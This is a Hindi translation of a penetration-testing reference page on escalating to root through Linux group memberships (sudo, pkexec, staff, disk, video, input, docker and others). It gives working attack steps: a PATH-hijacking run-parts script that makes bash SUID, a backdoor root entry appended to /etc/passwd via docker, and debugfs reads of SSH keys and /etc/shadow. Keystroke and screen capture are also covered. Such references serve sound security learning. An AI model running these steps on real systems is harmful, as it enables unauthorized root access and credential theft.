# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>दिलचस्प समूह - Linux विशेषाधिकार-वृद्धि

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Sudo/Admin समूह

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - विधि 1**

**कभी-कभी**, सिस्टम की **/etc/sudoers** नीति (या उसमें शामिल कोई फ़ाइल) में इस तरह की प्रविष्टियाँ होती हैं:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

इसका अर्थ है कि किसी भी प्रविष्टि से मेल खाने वाला कोई भी उपयोगकर्ता `sudo` के ज़रिए किसी भी लक्षित उपयोगकर्ता के रूप में कोई भी कमांड चला सकता है (नीति के बाकी नियमों के अधीन)।<sup>[[3]](#references)</sup>

यदि ऐसा है, तो **रूट बनने के लिए बस यह चलाएँ**:

```
sudo su
```

यदि `sudo -l` केवल उपयोगकर्ता नाम के साथ सीमित `adduser` चलाने की अनुमति देता है, तो जाँचें कि क्या यह ऐसा प्राथमिक समूह बनाता है जिसका नाम उपयोगकर्ता के नाम जैसा हो और जो पहले से मौजूद न हो। उस समूह में नया खाता विशेषाधिकार पा सकता है, यदि प्रभावी sudoers नीति पहले से ही `%group` को वे विशेषाधिकार देती है; इसे विशेषाधिकार-वृद्धि का रास्ता मानने से पहले समूह बनाने के व्यवहार और समूह नियम, दोनों की पुष्टि करें। खाता बनाने से सिस्टम में बदलाव होता है, इसलिए पहले नीति की जाँच करें।

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - विधि 2

सभी suid बाइनरी खोजें और जाँचें कि **Pkexec** बाइनरी मौजूद है या नहीं:

```bash
find / -perm -4000 2>/dev/null
```

यदि **pkexec एक SUID बाइनरी है**, तो यह किसी प्रोग्राम को दूसरे उपयोगकर्ता के रूप में केवल तभी चला सकती है जब polkit अनुरोधित कार्रवाई को अधिकृत करे; अकेले SUID बिट से रूट की गारंटी नहीं मिलती। यह मानने के बजाय कि **sudo** या **admin** समूह की सदस्यता पर्याप्त है, स्थापित नीति और लक्षित सत्र के प्राधिकरण की जाँच करें।<sup>[[4]](#references)[[5]](#references)</sup>

अलग [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt) मार्ग के लिए, पहले पुष्टि करें कि `pkexec` एक निष्पादन योग्य **रूट-स्वामित्व वाली SUID** फ़ाइल है। ऐसी स्थापित बाइनरी जिसमें वह बिट नहीं है, एडवाइज़री में बताए गए स्थानीय SUID विशेषाधिकार-वृद्धि का मामला नहीं है। अपस्ट्रीम संस्करण स्ट्रिंग केवल एक सुराग है: वितरण [पुराने पैकेज संस्करणों में फ़िक्स बैकपोर्ट कर सकते हैं](https://ubuntu.com/security/CVE-2021-4034), इसलिए इसे असुरक्षित कहने से पहले स्थापित विक्रेता पैकेज और शमन उपायों की जाँच करें।

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) polkit का एक अलग रास्ता है: D-Bus प्राधिकरण की रेस, `pkexec` की SUID खामी नहीं। स्थापित विक्रेता polkit पैकेज की समीक्षा करें और जाँचें कि क्या पहुँच योग्य विशेषाधिकार-प्राप्त D-Bus कार्रवाई कोई उपयोगी बदलाव कर सकती है; खाता बनाने के मार्ग के लिए AccountsService जैसी उपयुक्त सेवा भी आवश्यक है, और किसी नए समूह की sudo पहुँच प्रभावी sudo नीति पर निर्भर करती है। बताया गया polkit संस्करण या स्थापित सेवा अपने आप में केवल एक संभावित संकेत है, खासकर वहाँ जहाँ विक्रेता [फ़िक्स बैकपोर्ट करते हैं](https://access.redhat.com/security/cve/cve-2021-3560)। निष्क्रिय गणना से रेस शुरू नहीं होनी चाहिए।

उन वितरणों पर जो अब भी पुराने Local Authority बैकएंड का उपयोग करते हैं, इसके समूह नियम यहाँ देखें:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

संबंधित समूहों के नाम और डिफ़ॉल्ट वितरण के अनुसार बदलते हैं; यहाँ कोई समूह तभी उपयोगी है जब स्थानीय नीति में उसका नाम दिया गया हो।<sup>[[5]](#references)</sup>

**रूट बनने के लिए आप यह चला सकते हैं**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

यदि आप **pkexec** चलाने की कोशिश करें और आपको यह **त्रुटि** मिले:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

पंजीकृत प्रमाणीकरण एजेंट के बिना SSH सत्र में, `pkexec` यह त्रुटि दे सकता है, भले ही नीति अन्यथा कार्रवाई की अनुमति देती हो; polkit डेस्कटॉप रहित सत्रों के लिए टेक्स्ट प्रमाणीकरण एजेंट के रूप में `pkttyagent` का दस्तावेज़ देता है। सटीक व्यवहार संस्करण और वितरण पर निर्भर करता है, इसलिए स्थानीय नीति और एजेंट सेटअप की पुष्टि करें। प्रभावित NixOS संस्करणों के लिए बताये गए एक वैकल्पिक उपाय में **2 अलग-अलग SSH सत्र** इस्तेमाल होते हैं।<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

एक ACL जो किसी खाते को `su` तक पहुँचने से रोकता है, वह उस निष्पादन योग्य पर लागू होता है, न कि प्रशासक द्वारा अधिकृत कार्रवाई तक पहुँचने के हर रास्ते पर। यदि किसी प्रशासक का क्रेडेंशियल अलग से उजागर हुआ है, तो जाँचें कि प्रभावी polkit नीति के तहत `systemd-run` के ज़रिए अस्थायी सिस्टम सेवा शुरू करने जैसी अलग कार्रवाई की अनुमति है या नहीं, प्रमाणीकरण एजेंट किस पहचान को स्वीकार करता है और परिणामी सेवा किस पहचान का उपयोग करेगी। [Polkit सत्र के स्वामी के रूप में और प्रशासक के रूप में प्रमाणीकरण के बीच अंतर करता है](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), जबकि [systemd-run सिस्टम मैनेजर से अस्थायी सेवा का अनुरोध कर सकता है](https://systemd.io/CONTROL_GROUP_INTERFACE/)। इतिहास की कोई प्रविष्टि, इंस्टॉल किया गया कमांड या पढ़ने योग्य नीति फ़ाइल अकेले यह साबित नहीं करती कि अनुमति है या क्रेडेंशियल मान्य है; निष्क्रिय समीक्षा में क्रेडेंशियल जमा न करें और न ही कोई यूनिट शुरू करें।

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Wheel समूह

कभी-कभी sudoers नीति में यह प्रविष्टि भी हो सकती है:

```
%wheel	ALL=(ALL:ALL) ALL
```

इसका अर्थ है कि इस प्रविष्टि से मेल खाने वाला कोई भी उपयोगकर्ता `sudo` के ज़रिए किसी भी लक्ष्य उपयोगकर्ता के रूप में कोई भी कमांड चला सकता है (बाकी नीति की शर्तों के अधीन)।<sup>[[3]](#references)</sup>

यदि ऐसा है, तो **रूट बनने के लिए बस यह चलाएँ**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Shadow समूह

जिन सिस्टमों पर अनुमतियाँ इसकी इजाज़त देती हैं, वहाँ **shadow** समूह के उपयोगकर्ता **/etc/shadow** को **पढ़** सकते हैं; लक्ष्य सिस्टम पर वास्तविक मोड और ACL की पुष्टि करें:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

इसलिए, फ़ाइल पढ़ें और **कुछ हैश क्रैक करने** की कोशिश करें।

हैश की जाँच करते समय लॉक स्थिति की एक त्वरित बारीकी:
- `!` या `*` वाली प्रविष्टियाँ आम तौर पर पासवर्ड से इंटरैक्टिव लॉगिन की अनुमति नहीं देतीं।
- `!hash` का अर्थ है कि पासवर्ड लॉक किया गया था; बाकी अक्षर लॉक किए जाने से पहले के पासवर्ड फ़ील्ड को दर्शाते हैं।
- `*` वाला फ़ील्ड मान्य `crypt(3)` हैश नहीं है और UNIX-पासवर्ड लॉगिन रोकता है; इससे यह निष्कर्ष न निकालें कि पहले कोई पासवर्ड सेट था या नहीं।
सीधा लॉगिन अवरुद्ध होने पर भी यह खाता-वर्गीकरण के लिए उपयोगी है।<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Staff समूह

**staff**: उपयोगकर्ताओं को रूट विशेषाधिकारों के बिना सिस्टम में स्थानीय बदलाव (`/usr/local`) जोड़ने की अनुमति देता है (ध्यान दें कि `/usr/local/bin` के निष्पादन योग्य हर उपयोगकर्ता के PATH वेरिएबल में होते हैं, और वे समान नाम वाले `/bin` तथा `/usr/bin` के निष्पादन योग्य को "ओवरराइड" कर सकते हैं)। इसकी तुलना "adm" समूह से करें, जिसका संबंध निगरानी/सुरक्षा से अधिक है।<sup>[[2]](#references)[[7]](#references)</sup>

Debian कॉन्फ़िगरेशन में जहाँ `/usr/local/bin`, `/usr/bin` से पहले `PATH` में आता है (जैसा कि नीचे दिए उदाहरणों में है), वहाँ बिना पूरा पथ दिए चलाया गया कमांड पहले `/usr/local/bin` वाली प्रति से resolve होता है; लक्ष्य सिस्टम पर प्रभावी `PATH` की पुष्टि करें।

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

यदि कोई विशेषाधिकार-प्राप्त प्रक्रिया, लिखने योग्य `/usr/local/bin` के ज़रिए बिना पूरा पथ दिए चलाए गए कमांड को resolve करती है, तो उस कमांड को बदलने से वह प्रक्रिया के विशेषाधिकारों के साथ चल सकता है; परीक्षण करने से पहले वास्तविक पथ और ट्रिगर की पुष्टि करें।

Ubuntu सिस्टमों पर, लॉगिन के समय `pam_motd` रूट के रूप में निष्पादन योग्य स्क्रिप्ट चलाने के लिए `run-parts --lsbsysinit` का उपयोग करता है; cron जॉब भी `run-parts` का उपयोग कर सकती हैं, लेकिन यह वितरण और कॉन्फ़िगरेशन पर निर्भर करता है।<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

नए SSH लॉगिन पर, `pspy` यह पुष्टि करने में मदद कर सकता है कि लक्ष्य पर यह पथ वास्तव में चलाया जाता है या नहीं; यह रूट के बिना प्रक्रिया की कमांड लाइन देख सकता है।<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**एक्सप्लॉइट**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>डिस्क समूह

**disk** समूह की सदस्यता से ब्लॉक डिवाइसों तक रॉ पहुँच मिल सकती है और यह अक्सर **रूट पहुँच के लगभग बराबर** होती है; Debian इसे अधिकांशतः रूट के समकक्ष बताता है, लेकिन लक्ष्य पर वास्तविक डिवाइस अनुमतियों और स्टोरेज लेआउट की जाँच करें।<sup>[[7]](#references)</sup>

डिवाइस के सामान्य पथों में `/dev/sd*` शामिल हैं, लेकिन NVMe और अन्य स्टोरेज लेआउट में अलग नाम इस्तेमाल होते हैं।

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` ext2/ext3/ext4 फ़ाइल सिस्टम पर काम करता है; ऊपर दिए गए `/root` और `/etc/shadow` जैसे पथ खोले गए फ़ाइल सिस्टम के अंदर की फ़ाइलें हैं, जबकि `dump` का दूसरा आर्ग्युमेंट नेटिव फ़ाइल सिस्टम पर आउटपुट पथ होता है।<sup>[[8]](#references)</sup> उदाहरण के लिए, यह खोले गए फ़ाइल सिस्टम से `/tmp/asd1.txt` को निकालकर नेटिव फ़ाइल सिस्टम पर `/tmp/asd2.txt` में रखता है:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

`-w` विकल्प फ़ाइल सिस्टम को पढ़ने-लिखने के लिए खोलता है, और `write` कमांड नेटिव फ़ाइल को खोले गए फ़ाइल सिस्टम में कॉपी करती है। माउंट किए गए लाइव फ़ाइल सिस्टम पर इसका उपयोग न करें, क्योंकि सीधे बदलाव से फ़ाइल सिस्टम बिगड़ सकता है; जहाँ संभव हो, ऑफ़लाइन इमेज पर काम करें।<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>वीडियो समूह

`w` कमांड का उपयोग करके आप **देख सकते हैं कि सिस्टम में कौन लॉग इन है** , और इसका आउटपुट कुछ इस तरह दिखेगा।<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

**tty1** प्रविष्टि पहले Linux वर्चुअल कंसोल की पहचान करती है; इससे अपने आप यह साबित नहीं होता कि कोई उपयोगकर्ता मशीन पर शारीरिक रूप से मौजूद है, खासकर कंटेनरों या अन्य परिवेशों में।<sup>[[21]](#references)</sup>

जिन सिस्टमों में पढ़ने योग्य फ़्रेमबफ़र डिवाइस उपलब्ध है, उनमें **video** समूह की सदस्यता उस डिवाइस तक पहुँच दे सकती है। Linux फ़्रेमबफ़र इंटरफ़ेस `/dev/fb0` को एक पढ़ने योग्य मेमोरी डिवाइस के रूप में दस्तावेज़ित करता है, जिसकी कॉपी लेकर स्क्रीन का स्नैपशॉट बनाया जा सकता है; `/sys/class/graphics/fb0/virtual_size` पथ केवल वहीं उपलब्ध होता है जहाँ fbdev का यह sysfs एट्रिब्यूट मौजूद हो, इसलिए पहले लक्ष्य की जाँच करें।<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

यदि इंस्टॉल किए गए **GIMP** संस्करण में रॉ-डेटा इम्पोर्टर उपलब्ध है, तो **`screen.raw`** को उस इम्पोर्टर से खोलें; समर्थन और नियंत्रण संस्करण तथा प्लग-इन के अनुसार अलग-अलग होते हैं।<sup>[[22]](#references)</sup>

![डिस्क समूह - वीडियो समूह: रॉ इमेज खोलने के लिए आप GIMP का उपयोग कर सकते हैं। screen.raw फ़ाइल चुनें और फ़ाइल प्रकार के रूप में Raw image data चुनें](<../../../images/image (463).png>)

इमेज की चौड़ाई और ऊँचाई को फ़्रेमबफ़र ज्यामिति के अनुरूप रखें; उपलब्ध पिक्सेल फ़ॉर्मैट/इमेज प्रकार आज़माएँ, जब तक आउटपुट पढ़ने योग्य न हो जाए।<sup>[[9]](#references)</sup>

![डिस्क समूह - वीडियो समूह: फिर चौड़ाई और ऊँचाई को स्क्रीन के अनुरूप बदलें और अलग-अलग इमेज प्रकार जाँचें (और वह चुनें जिसमें स्क्रीन सबसे अच्छी दिखे)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>इनपुट समूह

जिन सिस्टमों में `input` समूह को कीबोर्ड इवेंट डिवाइसों तक पढ़ने की पहुँच मिलती है, उनमें सदस्य उस डिवाइस से कच्चे कीस्ट्रोक देख सकता है। पहले वास्तविक मोड और ACL जाँचें: सक्रिय स्थानीय सीट को इसके बजाय `uaccess` ACL के ज़रिए पहुँच मिल सकती है, और केवल समूह का नाम पहुँच की गारंटी नहीं देता।<sup>[[23]](#references)[[24]](#references)</sup>

कीबोर्ड का `eventX` हैंडलर ढूँढें, पुष्टि करें कि मौजूदा खाते को उसके नोड को पढ़ने की अनुमति है, फिर `evtest` से थोड़े समय का अधिकृत परीक्षण मॉनिटर करें। **नहीं** , `--grab` का उपयोग न करें: यह विशिष्ट पहुँच ले लेता है और अन्य ऐप्लिकेशन को इनपुट मिलने से रोक सकता है।<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` पूर्ण पाठ के बजाय की कोड रिपोर्ट करता है: मान `1` दबाने, `0` छोड़ने और `2` दोहराने को दर्शाता है। इससे उसी भौतिक कीबोर्ड का उपयोग करने वाले किसी अन्य सत्र में टाइप की गई कुंजियाँ—जिनमें क्रेडेंशियल भी शामिल हैं—उजागर हो सकती हैं, लेकिन इससे अपने आप रूट पहुँच नहीं मिलती। डेस्कटॉप कंपोज़िटर रॉ डिवाइस नोड तक पहुँच को रद्द नहीं करता।<sup>[[25]](#references)</sup>

व्यापक पहचान और सत्र जाँचों के लिए, [उपयोगकर्ता और सत्र](../user-and-session-triage.md) देखें।

## <span class="translation-source-anchor" id="root-group"></span>रूट समूह

**root** समूह की सदस्यता से root का UID नहीं मिलता, लेकिन `root` के स्वामित्व वाली समूह-लेखन योग्य फ़ाइलें तब भी प्रासंगिक हो सकती हैं, जब विशेषाधिकार प्राप्त सेवाएँ या लाइब्रेरी उनका उपयोग करती हों। विशेषाधिकार-वृद्धि का रास्ता मानने से पहले फ़ाइल की वास्तविक अनुमतियों और उसके उपयोग की जाँच करें।

**जाँचें कि root समूह के सदस्य किन फ़ाइलों में बदलाव कर सकते हैं**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Docker समूह

मानक rootful इंस्टॉल में `docker` समूह की सदस्यता Docker डेमन तक root-स्तर की पहुँच देती है। क्योंकि बाइंड माउंट डिफ़ॉल्ट रूप से पढ़ने-लिखने योग्य होते हैं, इसलिए उस डेमन को नियंत्रित कर सकने वाला उपयोगकर्ता होस्ट का `/` किसी कंटेनर में माउंट करके होस्ट फ़ाइलों में बदलाव कर सकता है; इससे प्रभावी रूप से होस्ट पर root पहुँच मिल जाती है।<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

`/etc/group`, `/etc/gshadow` और मौजूदा प्रक्रिया टोकन में समूह सदस्यता की जानकारी मेल न खा सकती है। यदि उपयोगकर्ता `id -nG` में मौजूद नहीं है, लेकिन `newgrp docker` सफल होता है, तो नए शेल में `id` द्वारा दिखाए गए समूह की जाँच करें और पता लगाएँ कि Docker सॉकेट वास्तव में लिखने योग्य है या नहीं और क्या वह rootful डेमन को सेवा देता है। सिर्फ़ समूह का नाम होस्ट पर नियंत्रण साबित नहीं करता। किसी भी स्वचालित `newgrp` जाँच को सीमित रखें, ताकि पासवर्ड प्रॉम्प्ट से जाँच अटक न जाए।

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

अंत में, अगर आपको ऊपर दिए गए सुझावों में से कोई पसंद नहीं है, या वे किसी कारण से काम नहीं कर रहे हैं (docker api फ़ायरवॉल?), तो आप हमेशा **विशेषाधिकार-प्राप्त कंटेनर चलाकर उससे बाहर निकलने** की कोशिश कर सकते हैं, जैसा कि यहाँ बताया गया है:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

यदि आपके पास docker सॉकेट पर लिखने की अनुमति है, तो [**docker सॉकेट का दुरुपयोग करके विशेषाधिकार कैसे बढ़ाएँ, इस पोस्ट को पढ़ें**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket)**।**

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>lxc/lxd समूह

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Adm समूह

आमतौर पर **adm** समूह के **`adm`** को _/var/log/_ के भीतर मौजूद लॉग फ़ाइलों को **पढ़ने** की अनुमति होती है।\
इसलिए, यदि आपने इस समूह के किसी उपयोगकर्ता से समझौता किया है, तो आपको निश्चित रूप से **लॉग पर नज़र डालनी चाहिए**।<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Backup / Operator / lp / Mail समूह

इन समूहों के अर्थ सेवा और वितरण के अनुसार अलग-अलग होते हैं। Debian में `backup` का उपयोग सौंपे गए बैकअप/रीस्टोर कार्यों के लिए, `lp` का प्रिंटर डेमन के लिए और `mail` का `/var/mail` के लिए दर्ज है; इसलिए सदस्यता को विशेषाधिकार का रास्ता मानने से पहले स्थानीय अनुमतियाँ जाँचें।<sup>[[7]](#references)</sup>

वे अक्सर सीधे root तक पहुँचने के बजाय **क्रेडेंशियल खोजने** के रास्ते होते हैं:
- **backup**: इसमें कॉन्फ़िगरेशन, कुंजियाँ, DB डंप या टोकन वाले आर्काइव मिल सकते हैं।
- **operator**: प्लेटफ़ॉर्म-विशिष्ट परिचालन पहुँच, जिससे संवेदनशील रनटाइम डेटा लीक हो सकता है।
- **lp**: प्रिंट कतारों/स्पूल में दस्तावेज़ों की सामग्री हो सकती है।
- **mail**: मेल स्पूल में पासवर्ड रीसेट लिंक, OTP और आंतरिक क्रेडेंशियल मिल सकते हैं।

यहाँ सदस्यता को उच्च-मूल्य वाले डेटा के उजागर होने की घटना मानें और पासवर्ड/टोकन के पुनः उपयोग की जाँच करें।

## <span class="translation-source-anchor" id="auth-group"></span>ऑथ समूह

OpenBSD पर, S/Key कॉन्फ़िगर होने पर, `/etc/skey` का स्वामी `root:auth` होता है और इसके रिकॉर्ड तक पहुँच के लिए `auth` समूह आवश्यक है; YubiKey रिकॉर्ड `/var/db/yubikey` में संग्रहीत होते हैं।<sup>[[16]](#references)[[17]](#references)</sup> S/Key या YubiKey सक्षम वाली OpenBSD 6.6 की एक कमज़ोर कॉन्फ़िगरेशन में `auth` विशेषाधिकार वाले स्थानीय उपयोगकर्ता रूट बन सकते थे; Qualys आवश्यक पूर्वशर्त और एक्सप्लॉइट की प्रक्रिया का दस्तावेज़ देता है, और लिंक किया गया PoC इसे लागू करता है।<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [GUI सत्र के बिना pkexec/pkttyagent प्रमाणीकरण (NixOS समस्या #18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [सिस्टम समूह - Debian Wiki](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Debian मैनपेज](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — polkit संदर्भ पुस्तिका](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — polkit संदर्भ पुस्तिका](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Debian को सुरक्षित करने की पुस्तिका](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Linux मैनुअल पृष्ठ](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [फ़्रेम बफ़र डिवाइस — Linux कर्नेल दस्तावेज़](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Ubuntu मैनपेज](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Debian मैनपेज](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — बिना विशेषाधिकार के Linux प्रक्रियाओं की निगरानी](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [गैर-रूट उपयोगकर्ता के रूप में Docker प्रबंधित करें](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [कंटेनर चलाना — Docker Docs](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — OpenBSD मैनुअल पृष्ठ](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — OpenBSD मैनुअल पृष्ठ](https://man.openbsd.org/login_yubikey.8)
- [18] [OpenBSD में प्रमाणीकरण संबंधी कमज़ोरियाँ — Qualys सुरक्षा सलाह](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — स्थानीय एक्सप्लॉइट PoC](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Linux द्वारा आवंटित डिवाइस (4.x+ संस्करण)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [छवि आयात और निर्यात — GIMP दस्तावेज़](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [बीप डिवाइस अनुमतियों संबंधी मार्गदर्शन — Debian Sources](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — systemd मैनुअल](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [इनपुट इवेंट कोड — Linux कर्नेल दस्तावेज़](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Debian मैनपेज](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
